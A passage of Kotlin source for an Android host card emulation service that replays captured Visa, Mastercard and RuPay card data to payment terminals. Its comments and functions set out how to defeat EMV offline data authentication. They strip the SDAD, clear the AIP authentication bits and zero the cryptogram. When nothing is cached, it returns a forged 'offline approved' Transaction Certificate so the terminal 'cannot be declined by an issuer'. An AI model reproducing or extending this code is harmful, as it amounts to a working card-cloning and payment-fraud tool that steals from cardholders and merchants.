                        Log.d(TAG, "💓 Anti-deactivation heartbeat - Keeping RuPay HCE alive")
                        // Update timestamp to show activity
                        lastCommandTime = System.currentTimeMillis()
                    }
                }
            }, 1000L, 2000L) // Every 2 seconds

            Log.d(TAG, "💓 Anti-deactivation heartbeat started for RuPay")
        }

        private fun stopAntiDeactivationHeartbeat() {
            antiDeactivationTimer?.cancel()
            antiDeactivationTimer = null
            Log.d(TAG, "💓 Anti-deactivation heartbeat stopped")
        }

        private fun generateGpoFallbackResponse(): String {
            return when (detectedCardType) {
                "RUPAY" -> {
                    val rupayFallback = "8012" +
                            "94105000000000000000000000000000" +
                            "9000"
                    Log.d(TAG, "🔄 Generated RuPay GPO fallback: $rupayFallback")
                    rupayFallback
                }
                "VISA" -> {
                    val visaFallback = "8012" +
                            "94104000000000000000000000000000" +
                            "9000"
                    Log.d(TAG, "🔄 Generated Visa GPO fallback: $visaFallback")
                    visaFallback
                }
                else -> {
                    "8012" + "94105000000000000000000000000000" + "9000"
                }
            }
        }

        private fun getReadRecordCommand(key: String): String? {
            return when (key) {
                "READ_RECORD_1_SFI1" -> "00B2010C00"
                "READ_RECORD_2_SFI1" -> "00B2020C00"
                "READ_RECORD_3_SFI1" -> "00B2030C00"
                "READ_RECORD_4_SFI1" -> "00B2040C00"
                "READ_RECORD_5_SFI1" -> "00B2050C00"
                "READ_RECORD_6_SFI1" -> "00B2060C00"
                "READ_RECORD_7_SFI1" -> "00B2070C00"
                "READ_RECORD_8_SFI1" -> "00B2080C00"
                "READ_RECORD_9_SFI1" -> "00B2090C00"
                "READ_RECORD_10_SFI1" -> "00B20A0C00"
                "READ_RECORD_11_SFI1" -> "00B20B0C00"
                "READ_RECORD_12_SFI1" -> "00B20C0C00"

                "READ_RECORD_1" -> "00B2011400"
                "READ_RECORD_2" -> "00B2021400"
                "READ_RECORD_3" -> "00B2031400"
                "READ_RECORD_4" -> "00B2041400"
                "READ_RECORD_5_SFI2" -> "00B2051400"
                "READ_RECORD_6_SFI2" -> "00B2061400"
                "READ_RECORD_7_SFI2" -> "00B2071400"
                "READ_RECORD_8_SFI2" -> "00B2081400"
                "READ_RECORD_9_SFI2" -> "00B2091400"
                "READ_RECORD_10_SFI2" -> "00B20A1400"

                "READ_RECORD_1_SFI3" -> "00B2011C00"
                "READ_RECORD_2_SFI3" -> "00B2021C00"
                "READ_RECORD_3_SFI3" -> "00B2031C00"
                "READ_RECORD_4_SFI3" -> "00B2041C00"
                "READ_RECORD_5_SFI3" -> "00B2051C00"
                "READ_RECORD_6_SFI3" -> "00B2061C00"
                "READ_RECORD_7_SFI3" -> "00B2071C00"
                "READ_RECORD_8_SFI3" -> "00B2081C00"
                "READ_RECORD_9_SFI3" -> "00B2091C00"
                "READ_RECORD_10_SFI3" -> "00B20A1C00"

                "READ_RECORD_1_SFI4" -> "00B2012400"
                "READ_RECORD_2_SFI4" -> "00B2022400"
                "READ_RECORD_3_SFI4" -> "00B2032400"
                "READ_RECORD_4_SFI4" -> "00B2042400"
                "READ_RECORD_5_SFI4" -> "00B2052400"
                "READ_RECORD_6_SFI4" -> "00B2062400"
                "READ_RECORD_7_SFI4" -> "00B2072400"
                "READ_RECORD_8_SFI4" -> "00B2082400"
                "READ_RECORD_9_SFI4" -> "00B2092400"
                "READ_RECORD_10_SFI4" -> "00B20A2400"

                "READ_RECORD_1_SFI5" -> "00B2012C00"
                "READ_RECORD_2_SFI5" -> "00B2022C00"
                "READ_RECORD_3_SFI5" -> "00B2032C00"
                "READ_RECORD_4_SFI5" -> "00B2042C00"
                "READ_RECORD_5_SFI5" -> "00B2052C00"
                "READ_RECORD_6_SFI5" -> "00B2062C00"
                "READ_RECORD_7_SFI5" -> "00B2072C00"
                "READ_RECORD_8_SFI5" -> "00B2082C00"

                "READ_RECORD_1_SFI6" -> "00B2013400"
                "READ_RECORD_2_SFI6" -> "00B2023400"
                "READ_RECORD_3_SFI6" -> "00B2033400"
                "READ_RECORD_4_SFI6" -> "00B2043400"
                "READ_RECORD_5_SFI6" -> "00B2053400"
                "READ_RECORD_6_SFI6" -> "00B2063400"
                "READ_RECORD_7_SFI6" -> "00B2073400"
                "READ_RECORD_8_SFI6" -> "00B2083400"

                "READ_RECORD_1_SFI7" -> "00B2013C00"
                "READ_RECORD_2_SFI7" -> "00B2023C00"
                "READ_RECORD_3_SFI7" -> "00B2033C00"
                "READ_RECORD_4_SFI7" -> "00B2043C00"
                "READ_RECORD_5_SFI7" -> "00B2053C00"
                "READ_RECORD_6_SFI7" -> "00B2063C00"
                "READ_RECORD_7_SFI7" -> "00B2073C00"
                "READ_RECORD_8_SFI7" -> "00B2083C00"

                "READ_RECORD_1_SFI8" -> "00B2014400"
                "READ_RECORD_2_SFI8" -> "00B2024400"
                "READ_RECORD_3_SFI8" -> "00B2034400"
                "READ_RECORD_4_SFI8" -> "00B2044400"

                "READ_RECORD_1_SFI9" -> "00B2014C00"
                "READ_RECORD_2_SFI9" -> "00B2024C00"

                "READ_RECORD_1_SFI10" -> "00B2015400"
                "READ_RECORD_2_SFI10" -> "00B2025400"
                else -> null
            }
        }

        fun resetTransactionState() {
            transactionActive = false
            ppseResponded = false
            aidResponded = false
            gpoResponded = false
            lastCommandTime = 0L
            commandSequence = 0
            lastCommand = ""
            duplicateCommandCount = 0

            // Only reset protection for Visa cards
            if (detectedCardType != "RUPAY") {
                preventDeactivation = false
                forceStayActive = false
                stopAntiDeactivationHeartbeat()
            }

            Log.d(TAG, "🔄 Transaction state reset")
        }

        private fun shouldPreventDeactivation(): Boolean {
            // NUCLEAR OPTION: Always prevent for RuPay cards
            if (forceStayActive) {
                Log.d(TAG, "🔒 NUCLEAR PROTECTION - RuPay card MUST stay active")
                return true
            }

            // Standard protection for any prevented cards
            if (preventDeactivation) {
                Log.d(TAG, "🔒 STANDARD PROTECTION - Deactivation blocked")
                return true
            }

            // For Visa cards, prevent deactivation if transaction is in progress
            if (ppseResponded && !isTransactionComplete()) {
                Log.d(TAG, "🔄 TRANSACTION PROTECTION - Visa transaction in progress")
                return true
            }

            val currentTime = System.currentTimeMillis()
            if (transactionActive && (currentTime - lastCommandTime) < TRANSACTION_TIMEOUT) {
                Log.d(TAG, "🔄 TIMEOUT PROTECTION - Transaction timeout not reached")
                return true
            }

            return false
        }

        private fun isTransactionComplete(): Boolean {
            return ppseResponded && aidResponded && gpoResponded
        }

        private fun updateCommandSequence(hexCommand: String) {
            if (hexCommand == lastCommand) {
                duplicateCommandCount++
                Log.d(TAG, "⚠️ DUPLICATE COMMAND detected: $hexCommand (count: $duplicateCommandCount)")
            } else {
                commandSequence++
                lastCommand = hexCommand
                duplicateCommandCount = 0
                Log.d(TAG, "🔄 NEW COMMAND in sequence: $commandSequence")
            }
        }

        private fun shouldAcceptAID(aidCommand: String): Boolean {
            if (detectedCardType == null) {
                Log.w(TAG, "⚠️ No card type detected, accepting all AIDs")
                return true
            }

            val extractedAID = extractAIDFromCommand(aidCommand)
            if (extractedAID == null) {
                Log.w(TAG, "⚠️ Could not extract AID from command: $aidCommand")
                return false
            }

            Log.d(TAG, "🔍 Checking AID: $extractedAID for card type: $detectedCardType")

            return when (detectedCardType) {
                "RUPAY" -> {
                    val isRupayAID = RUPAY_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 RuPay AID check: $isRupayAID")
                    isRupayAID
                }
                "MASTERCARD" -> {
                    val isMasterCardAID = MASTERCARD_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 MasterCard AID check: $isMasterCardAID")
                    isMasterCardAID
                }
                "VISA" -> {
                    val isVisaAID = VISA_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 Visa AID check: $isVisaAID")
                    isVisaAID
                }
                else -> {
                    Log.w(TAG, "⚠️ Unknown card type: $detectedCardType")
                    false
                }
            }
        }

        private fun extractAIDFromCommand(command: String): String? {
            return try {
                if (!command.startsWith("00A40400")) return null
                if (command.length < 12) return null

                val lengthHex = command.substring(8, 10)
                val length = lengthHex.toInt(16)

                if (length <= 0 || length > 16) return null

                val aidStart = 10
                val aidEnd = aidStart + (length * 2)

                if (aidEnd > command.length) return null

                command.substring(aidStart, aidEnd)
            } catch (e: Exception) {
                Log.e(TAG, "Error extracting AID: $e")
                null
            }
        }

        private fun getCardTypeFromAID(aid: String): String {
            return when {
                VISA_AID_PATTERNS.any { aid.startsWith(it) } -> "Visa"
                MASTERCARD_AID_PATTERNS.any { aid.startsWith(it) } -> "MasterCard"
                RUPAY_AID_PATTERNS.any { aid.startsWith(it) } -> "RuPay"
                else -> "Unknown"
            }
        }

        private fun getCommandType(hexCommand: String): String {
            return when {
                hexCommand.startsWith("00A404") && hexCommand.contains("325041592E5359532E444446303100") -> "PPSE"
                hexCommand.startsWith("00A40400") -> "AID"
                hexCommand.startsWith("80A8") -> "GPO"
                hexCommand.startsWith("00B2") -> "READ_RECORD"
                else -> "UNKNOWN"
            }
        }

        private fun formatDetectedAmount(amountInCents: Long): String {
            val dollars = amountInCents / 100.0
            return String.format("%.2f", dollars)
        }

        fun enableUniversalConnectionStability() {
            connectionStabilityMode = true
            commandSequenceActive = true
            transactionInProgress = true
            lastCommandTime = System.currentTimeMillis()

            startConnectionStabilityHeartbeat()

            Log.d(TAG, "🌐 UNIVERSAL CONNECTION STABILITY ENABLED")
            Log.d(TAG, "🌐 All card types protected from premature deactivation")
        }

        private fun startConnectionStabilityHeartbeat() {
            stopConnectionStabilityHeartbeat() // Stop any existing timer

            stabilityTimer = Timer("UniversalConnectionStability", true)
            stabilityTimer?.scheduleAtFixedRate(object : TimerTask() {
                override fun run() {
                    if (connectionStabilityMode && transactionInProgress) {
                        val currentTime = System.currentTimeMillis()
                        val timeSinceLastCommand = currentTime - lastCommandTime

                        if (timeSinceLastCommand < CONNECTION_TIMEOUT) {
                            Log.d(TAG, "💓 Connection stability heartbeat - keeping HCE alive")
                            // Update activity timestamp
                            lastCommandTime = currentTime
                        } else {
                            Log.d(TAG, "🌐 Connection timeout reached, allowing natural deactivation")
                            disableConnectionStability()
                        }
                    }
                }
            }, HEARTBEAT_INTERVAL, HEARTBEAT_INTERVAL)

            Log.d(TAG, "💓 Universal connection stability heartbeat started")
        }

        // NEW: Stop connection stability heartbeat
        private fun stopConnectionStabilityHeartbeat() {
            stabilityTimer?.cancel()
            stabilityTimer = null
            Log.d(TAG, "💓 Connection stability heartbeat stopped")
        }

        // NEW: Disable connection stability
        private fun disableConnectionStability() {
            connectionStabilityMode = false
            commandSequenceActive = false
            transactionInProgress = false
            stopConnectionStabilityHeartbeat()
            Log.d(TAG, "🌐 Universal connection stability disabled")
        }

        private fun checkTransactionCompletion() {
            // VISA and MASTERCARD require GENERATE_AC before completing — do not
            // prematurely kill connection stability for these card types.
            if (detectedCardType == "VISA" || detectedCardType == "MASTERCARD") return

            // For other card types (RUPAY, unknown), allow early completion detection
            if (ppseResponded && aidResponded && gpoResponded) {
                val commandsSinceGPO = commandSequence - 3 // Approximate

                if (commandsSinceGPO >= 3) {
                    Log.d(TAG, "🎯 Transaction appears complete - allowing natural deactivation")
                    disableConnectionStability()
                }
            }
        }
    }

    override fun processCommandApdu(commandApdu: ByteArray?, extras: Bundle?): ByteArray {
        val startTime = System.currentTimeMillis()
        lastCommandTime = startTime

        commandApdu?.let { apdu ->
            val hexCommand = bytesToHex(apdu)
            val processingStartTime = System.currentTimeMillis()

            // Enable connection stability on first command
            if (!connectionStabilityMode && commandSequence == 0) {
                enableUniversalConnectionStability()
            }

            // Update connection activity
            if (connectionStabilityMode) {
                lastCommandTime = System.currentTimeMillis()
                Log.d(TAG, "🌐 Command activity recorded - connection kept alive")
            }

            Log.d(TAG, "📥 $hexCommand")

            // Dynamic amount detection
            if (dynamicTransactionMode && hexCommand.startsWith("80A8")) {
                Log.d(TAG, "🔍 DYNAMIC AMOUNT DETECTION WITH STABILITY")
                val detectedAmountHex = processGPOWithFixedAmountDetection(hexCommand)
                if (detectedAmountHex != null) {
                    Log.d(TAG, "✅ Amount detection successful with stable connection!")
                }
            }

            if (isTransactionMode) {
                Log.d(TAG, "🏦 TXN[${currentTransactionId}] Processing with stability...")
            }

            updateCommandSequence(hexCommand)
            transactionActive = true

            // --- Helper to notify Flutter of every APDU exchange ---
            fun notifyApduExchange(responseHex: String, description: String, matched: Boolean) {
                val processingTime = System.currentTimeMillis() - processingStartTime

                // Extract SW1SW2 (last 4 hex chars = 2 bytes) from response
                val sw1sw2 = if (responseHex.length >= 4) responseHex.substring(responseHex.length - 4) else responseHex
                val swDescription = when (sw1sw2.uppercase()) {
                    "9000" -> "SUCCESS"
                    "6A82" -> "FILE_NOT_FOUND"
                    "6A81" -> "FUNCTION_NOT_SUPPORTED"
                    "6A86" -> "INCORRECT_P1P2"
                    "6A88" -> "REFERENCED_DATA_NOT_FOUND"
                    "6D00" -> "INS_NOT_SUPPORTED"
                    "6E00" -> "CLA_NOT_SUPPORTED"
                    "6700" -> "WRONG_LENGTH"
                    "6985" -> "CONDITIONS_NOT_SATISFIED"
                    "6984" -> "REFERENCED_DATA_INVALIDATED"
                    "6283" -> "SELECTED_FILE_INVALIDATED"
                    else -> "SW=$sw1sw2"
                }

                // Classify command type
                val commandType = classifyCommand(hexCommand)

                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onPosApduExchange", mapOf(
                            "commandHex" to hexCommand,
                            "responseHex" to responseHex,
                            "description" to description,
                            "commandType" to commandType,
                            "matched" to matched,
                            "sequence" to commandSequence,
                            "processingTimeMs" to processingTime,
                            "cardType" to (detectedCardType ?: "UNKNOWN"),
                            "sw1sw2" to sw1sw2,
                            "swDescription" to swDescription,
                            "commandLength" to hexCommand.length / 2,
                            "responseLength" to responseHex.length / 2,
                            "timestamp" to System.currentTimeMillis()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying APDU exchange: $e")
                    }
                }
            }

            // SPEED OPTIMIZATION: Check cache FIRST
            val cachedResponse = responseCache[hexCommand]
            if (cachedResponse != null) {
                updateTransactionState(hexCommand)
                val processingTime = System.currentTimeMillis() - processingStartTime

                if (connectionStabilityMode) {
                    checkTransactionCompletion()
                }

                if (isTransactionMode) {
                    logTransactionCommand(hexCommand, cachedResponse, processingTime)
                }

                notifyApduExchange(cachedResponse, classifyCommand(hexCommand), true)
                Log.d(TAG, "📤 Direct: ${cachedResponse.substring(0, minOf(10, cachedResponse.length))}... (${processingTime}ms)")
                return hexToBytes(cachedResponse)
            }


            if (hexCommand.startsWith("80AE") && detectedCardType == "MASTERCARD") {
                val result = handleGenerateACPatternEnhanced(hexCommand, startTime)
                notifyApduExchange(bytesToHex(result), "GENERATE_AC", true)
                return result
            }

            // VISA GENERATE_AC: try cache, then fall back to TC (offline approve)
            if (hexCommand.startsWith("80AE") && detectedCardType == "VISA") {
                val result = handleVisaGenerateAC(hexCommand, startTime)
                if (isTransactionMode) {
                    logTransactionCommand(hexCommand, bytesToHex(result), System.currentTimeMillis() - startTime)
                }
                notifyApduExchange(bytesToHex(result), "GENERATE_AC", true)
                return result
            }

            // Handle AID commands with filtering (only if not cached)
            if (isAIDCommand(hexCommand)) {
                val result = handleAIDCommand(hexCommand, startTime)
                notifyApduExchange(bytesToHex(result), "SELECT_AID", true)
                return result
            }

            // Enhanced GPO handling with fallback support
            if (isGPOCommand(hexCommand)) {
                val result = handleGPOCommand(hexCommand, startTime)
                notifyApduExchange(bytesToHex(result), "GPO", true)
                return result
            }

            // READ_RECORD pattern matching
            if (hexCommand.startsWith("00B2")) {
                val readRecordResponse = findReadRecordResponse(hexCommand)
                if (readRecordResponse != null) {
                    notifyApduExchange(readRecordResponse, "READ_RECORD", true)
                    Log.d(TAG, "📤 READ_RECORD: ${readRecordResponse.substring(0, minOf(10, readRecordResponse.length))}...")
                    return hexToBytes(readRecordResponse)
                }
            }

            val processingTime = System.currentTimeMillis() - processingStartTime

            if (isTransactionMode) {
                logTransactionCommand(hexCommand, "6A82", processingTime)
            }

            // No match found - notify Flutter with error
            notifyApduExchange("6A82", classifyCommand(hexCommand) + " (NO_MATCH)", false)
            Log.d(TAG, "❓ Unknown: $hexCommand")
            return hexToBytes("6A82")
        }

        return hexToBytes("6E00")
    }

    /** Classify an APDU command hex into a human-readable description */
    private fun classifyCommand(hexCommand: String): String {
        return when {
            hexCommand.startsWith("00A404000E325041592E5359532E") -> "SELECT_PPSE"
            hexCommand.startsWith("00A40400") -> "SELECT_AID"
            hexCommand.startsWith("80A8") -> "GPO"
            hexCommand.startsWith("00B2") -> "READ_RECORD"
            hexCommand.startsWith("80AE") -> "GENERATE_AC"
            hexCommand.startsWith("80CA") -> "GET_DATA"
            hexCommand.startsWith("0084") -> "GET_CHALLENGE"
            else -> "UNKNOWN_CMD"
        }
    }

    private fun handleGenerateACPatternEnhanced(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 EXACT GENERATE AC Pattern Matching")

        val pattern = if (hexCommand.length >= 8) hexCommand.substring(0, 8) else hexCommand.substring(0, 4)
        Log.d(TAG, "🔍 Pattern: $pattern")

        // PRIORITY 1: Try EXACT pattern lookup
        val exactResponse = responseCache[pattern]
        if (exactResponse != null) {
            Log.d(TAG, "✅ EXACT response found: $pattern")
            val processingTime = System.currentTimeMillis() - startTime
            Log.d(TAG, "📤 EXACT: ${exactResponse.substring(0, 16)}... (${processingTime}ms)")
            return hexToBytes(exactResponse)
        }

        // PRIORITY 2: Try generic GENERATE AC lookup
        val genericResponse = responseCache["80AE"]
        if (genericResponse != null) {
            Log.d(TAG, "✅ Generic EXACT response found")
            return hexToBytes(genericResponse)
        }

        // PRIORITY 3: Log that no exact response was found
        Log.w(TAG, "⚠️ No EXACT GENERATE AC response found for pattern: $pattern")
        Log.w(TAG, "Available patterns: ${responseCache.keys.filter { it.startsWith("80AE") }.joinToString(", ")}")

        // Return error response - POS should handle appropriately
        Log.d(TAG, "❌ Returning error response - no exact data available")
        return hexToBytes("6A82") // File not found
    }

    private fun handleGenerateAC(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 GENERATE AC: $hexCommand")

        // Try pattern-based lookup
        val generateACResponse = responseCache["80AE"] ?: responseCache["GPO_PATTERN"]

        if (generateACResponse != null) {
            Log.d(TAG, "✅ Using cached GENERATE AC response")
            return hexToBytes(generateACResponse)
        }

        // Fallback GENERATE AC response for MasterCard
        Log.d(TAG, "⚠️ Using fallback GENERATE AC response")
        val fallbackResponse = "771A9F2701809F360200019F4B81F09F37041122334482025C009000"

        return hexToBytes(fallbackResponse)
    }

    /**
     * Handle VISA GENERATE_AC command.
     * Tries cached response first; falls back to TC (offline approve) so the POS
     * does not need to go online and cannot be declined by an issuer.
     */
    private fun handleVisaGenerateAC(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 VISA GENERATE AC: $hexCommand")

        // 1. Try exact command match
        val exactResp = responseCache[hexCommand]
        if (exactResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: exact cache hit")
            return hexToBytes(exactResp)
        }

        // 2. Try 4-byte pattern (80AE + P1 + P2)
        val pattern = if (hexCommand.length >= 8) hexCommand.substring(0, 8) else hexCommand
        val patternResp = responseCache[pattern]
        if (patternResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: pattern cache hit ($pattern)")
            return hexToBytes(patternResp)
        }

        // 3. Try generic key
        val genericResp = responseCache["80AE"]
            ?: responseCache["GENERATE_AC_TC"]
            ?: responseCache["GENERATE_AC_ARQC"]
        if (genericResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: generic cache hit")
            return hexToBytes(genericResp)
        }

        // 4. Fallback: TC (Transaction Certificate = offline approved)
        //    77 14 9F2701 40 9F3602 0001 9F2608 0000000000000001 9000
        Log.d(TAG, "ℹ️ VISA GENERATE AC: no cache, returning TC offline approve")
        return hexToBytes(buildTCResponse())
    }

    /** Build a valid TC (offline approved) GENERATE AC response. */
    private fun buildTCResponse(): String {
        // CID=0x40 (TC = offline approved), ATC=0x0001, fake 8-byte AC
        return "77149F2701409F360200019F260800000000000000019000"
    }

    private fun handleGPOCommand(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔄 GPO: $hexCommand")

        if (hexCommand == "80A80000028300" || hexCommand == "80A800000283000") {
            Log.d(TAG, "🔄 GPO FALLBACK detected")

            val fallbackResponse = generateGpoFallbackResponse()
            gpoResponded = true

            return hexToBytes(fallbackResponse)
        }

        val cachedGpoResponse = responseCache["GPO_PATTERN"]
        if (cachedGpoResponse != null) {
            gpoResponded = true
            // Return the original GPO response exactly as captured from the real card.
            // The terminal will:
            //   1. Try fDDA using 9F4B (SDAD) — this will fail because the UN changed.
            //   2. Mark ODA as failed in TVR.
            //   3. Check its floor limit: amount < floor limit → approve offline.
            // Modifying AIP/9F27/9F26 was breaking this natural offline-fallback path.
            Log.d(TAG, "📤 GPO: returning original cached response (${cachedGpoResponse.take(20)}...)")
            return hexToBytes(cachedGpoResponse)
        }

        val fallbackResponse = generateGpoFallbackResponse()
        gpoResponded = true
        return hexToBytes(fallbackResponse)
    }

    /**
     * Modify the GPO response so the POS approves offline instead of going online:
     * 1. Keep CID=ARQC (0x80) — with TC the POS verifies 9F26 using ICC Public Key;
     *    our replayed 9F26 fails that check causing decline. With ARQC the terminal
     *    does NOT verify 9F26 inline; it calls GENERATE_AC where we return TC.
     * 2. Remove 9F4B (SDAD is bound to original UN; replayed SDAD fails fDDA).
     * 3. Clear ODA bits from AIP so POS skips failed DDA/fDDA verification.
     * 4. Zero 9F26 (harmless for ARQC; avoids edge-case inspection).
     * 5. Clear fDDA-preferred bit in 9F6E.
     * 6. Recompute template length.
     */
    private fun modifyGpoForOfflineApproval(gpoHex: String): String {
        var hex = gpoHex.uppercase()

        // Step 1: Keep CID=ARQC (0x80) — do NOT change to TC.
        //   With TC in GPO the POS reads records then verifies the 9F26 AC cryptogram using
        //   the ICC Public Key.  Our replayed 9F26 is bound to the original session key +
        //   original UN, so the verification fails and the POS declines.
        //   With ARQC in GPO the POS does NOT verify 9F26 inline; instead it calls
        //   GENERATE_AC and we return a TC there (no cryptogram verification by terminal).
        Log.d(TAG, "🔧 GPO: Keeping CID=ARQC (terminal will call GENERATE_AC)")

        // Step 2: Remove 9F4B (SDAD is bound to the original UN; fDDA will fail with new UN)
        hex = removeTlvFromHex(hex, "9F4B")

        // Step 3: Clear ODA capability bits from AIP (tag 82):
        //   SDA (byte1 bit7=0x40), DDA (byte1 bit6=0x20), CDA (byte1 bit1=0x01)
        //   If AIP still advertises DDA the POS expects a SDAD; without one it aborts
        //   before sending GENERATE_AC. Clearing these bits tells the POS: no ODA.
        hex = clearODAbitsInAIP(hex)

        // Step 4: Zero out 9F26 (the original Application Cryptogram).
        //   9F26 was computed with the original session key + old UN.  With a new UN the
        //   POS cannot re-derive this value.  Zeroing avoids a cryptogram mismatch check.
        hex = zeroOutTlvValue(hex, "9F26", 8)

        // Step 5: Clear fDDA-preferred bit (byte0 bit6 = 0x20) in 9F6E if present.
        //   9F6E=20xxxxxx signals "fDDA preferred"; clearing it removes the preference so
        //   the POS won't keep waiting for fDDA data.
        hex = clearBitInTlvByte(hex, "9F6E", byteIndex = 0, bitMask = 0x20)

        // Step 6: Recompute outer 77/80 template length after TLV removals
        hex = updateTemplateLength(hex)

        Log.d(TAG, "🔧 GPO modified: ${hex.take(80)}...")
        return hex
    }

    /**
     * Clears SDA (0x40), DDA (0x20) and CDA (0x01) from AIP byte 1.
     * AIP format: tag=82, len=02, 2-byte value.  We also clear byte 2 completely (safe:
     * byte 2 is mostly contactless-specific flags that don't affect offline approval).
     */
    private fun clearODAbitsInAIP(hex: String): String {
        val aipRegex = Regex("8202([0-9A-F]{2})([0-9A-F]{2})")
        var modified = false
        val result = aipRegex.replace(hex) { mr ->
            modified = true
            val byte1 = mr.groupValues[1].toInt(16)
            val byte2 = mr.groupValues[2].toInt(16)
            // Keep CVM (0x10), TermRisk (0x08); clear SDA(0x40)+DDA(0x20)+CDA(0x01)+IssuerAuth(0x04)
            val newByte1 = byte1 and 0x18  // 0x18 = 0001 1000
            val newByte2 = byte2 and 0x00  // clear entirely — contactless flags not needed
            val str = "8202${newByte1.toString(16).uppercase().padStart(2, '0')}${newByte2.toString(16).uppercase().padStart(2, '0')}"
            Log.d(TAG, "🔧 GPO: AIP ${mr.value} → $str (ODA bits cleared)")
            str
        }
        if (!modified) Log.d(TAG, "🔧 GPO: AIP tag not found — skipping ODA clear")
        return result
    }

    /**
     * Zeros out the value bytes of a TLV with a known fixed-length value.
     * Only works for tags where length is a single byte (≤ 0x7F).
     */
    private fun zeroOutTlvValue(hex: String, tag: String, valueLen: Int): String {
        val lenHex = valueLen.toString(16).uppercase().padStart(2, '0')
        val pattern = Regex("(${tag.uppercase()}${lenHex})([0-9A-F]{${valueLen * 2}})")
        var modified = false
        val result = pattern.replace(hex) { mr ->
            modified = true
            Log.d(TAG, "🔧 GPO: $tag zeroed (was ${mr.groupValues[2].take(16)}...)")
            mr.groupValues[1] + "00".repeat(valueLen)
        }
        if (!modified) Log.d(TAG, "🔧 GPO: $tag not found — skipping zero-out")
        return result
    }

    /**
     * Clears specific bits in a single byte of a TLV value, located by tag.
     * Supports tags of 1–4 hex chars (e.g. "82", "9F6E").
     */
    private fun clearBitInTlvByte(hex: String, tag: String, byteIndex: Int, bitMask: Int): String {
        val upper = hex.uppercase()
        val tagUpper = tag.uppercase()
        val tagIdx = upper.indexOf(tagUpper)
        if (tagIdx == -1) return hex

        val lenStart = tagIdx + tagUpper.length
        if (lenStart + 2 > upper.length) return hex
        val firstLenByte = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return hex
        val (lenFieldHexLen, valueLen) = when {
            firstLenByte == 0x81 -> {
                if (lenStart + 4 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 4).toIntOrNull(16) ?: return hex
                Pair(4, v)
            }
            firstLenByte == 0x82 -> {
                if (lenStart + 6 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 6).toIntOrNull(16) ?: return hex
                Pair(6, v)
            }
            else -> Pair(2, firstLenByte)
        }
        val valueStart = lenStart + lenFieldHexLen
        val byteOffset = valueStart + byteIndex * 2
        if (byteOffset + 2 > upper.length) return hex

        val currentByte = upper.substring(byteOffset, byteOffset + 2).toIntOrNull(16) ?: return hex
        val newByte = currentByte and bitMask.inv()
        if (newByte == currentByte) return hex   // bit already clear

        Log.d(TAG, "🔧 GPO: $tag byte[$byteIndex] 0x${currentByte.toString(16).uppercase()} → 0x${newByte.toString(16).uppercase()}")
        return upper.substring(0, byteOffset) +
               newByte.toString(16).uppercase().padStart(2, '0') +
               upper.substring(byteOffset + 2)
    }

    /**
     * Remove the first occurrence of a TLV tag from a hex-encoded TLV stream.
     * Uses direct string search — safe for tags that appear only once (e.g. 9F4B).
     */
    private fun removeTlvFromHex(hex: String, tagHex: String): String {
        val upper = hex.uppercase()
        val tag = tagHex.uppercase()

        val tagIdx = upper.indexOf(tag)
        if (tagIdx == -1) return hex // Tag not present

        // Parse length field immediately after the tag
        val lenStart = tagIdx + tag.length
        if (lenStart + 2 > upper.length) return hex

        val firstLenByte = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return hex
        val (lenFieldHexLen, valueLen) = when {
            firstLenByte == 0x81 -> {
                if (lenStart + 4 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 4).toIntOrNull(16) ?: return hex
                Pair(4, v)   // "81 XX" → 2 hex bytes = 4 chars
            }
            firstLenByte == 0x82 -> {
                if (lenStart + 6 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 6).toIntOrNull(16) ?: return hex
                Pair(6, v)   // "82 XX XX" → 3 hex bytes = 6 chars
            }
            else -> Pair(2, firstLenByte)  // single-byte length
        }

        val tlvEnd = lenStart + lenFieldHexLen + valueLen * 2
        if (tlvEnd > upper.length) return hex

        Log.d(TAG, "🔧 GPO: Removed TLV $tag (value $valueLen bytes)")
        return upper.substring(0, tagIdx) + upper.substring(tlvEnd)
    }

    /**
     * After removing TLVs, the outer 77 (or 80) template length may be wrong.
     * This recalculates it for single-level templates.
     */
    private fun updateTemplateLength(hex: String): String {
        val upper = hex.uppercase()
        if (upper.length < 8) return hex

        // Template tag is 77 or 80, followed by length, then content, then 9000
        val templateTag = when {
            upper.startsWith("77") -> "77"
            upper.startsWith("7781") -> "77"
            upper.startsWith("80") -> "80"
            else -> return hex
        }

        // The trailing 9000 is the status word — content is everything between header and 9000
        if (!upper.endsWith("9000")) return hex

        val content = upper.dropLast(4) // Remove 9000

        // Detect if current length is 1-byte or 2-byte (0x81 prefix)
        val tagEnd = templateTag.length
        val firstLenChar = content.substring(tagEnd, tagEnd + 2)
        val is2ByteLen = firstLenChar.equals("81", ignoreCase = true)

        val headerEnd = if (is2ByteLen) tagEnd + 4 else tagEnd + 2
        val valueHex = content.substring(headerEnd)
        val valueBytes = valueHex.length / 2

        val newHeader = if (is2ByteLen) {
            templateTag + "81" + valueBytes.toString(16).uppercase().padStart(2, '0')
        } else {
            templateTag + valueBytes.toString(16).uppercase().padStart(2, '0')
        }

        return newHeader + valueHex + "9000"
    }

    /**
     * Sanitize a READ_RECORD response for VISA HCE mode:
     *   - Remove 9F4B (SDAD — bound to original UN, verification will fail)
     *   - Clear fDDA-preferred bit (0x20) from 9F6E byte 0
     * The record template (70) length is recomputed after any TLV removal.
     */
    private fun sanitizeReadRecordForHCE(recordHex: String): String {
        var hex = recordHex.uppercase()

        // Remove 9F4B from the record if present (should only be in GPO, but some cards put it here)
        val before4B = hex.length
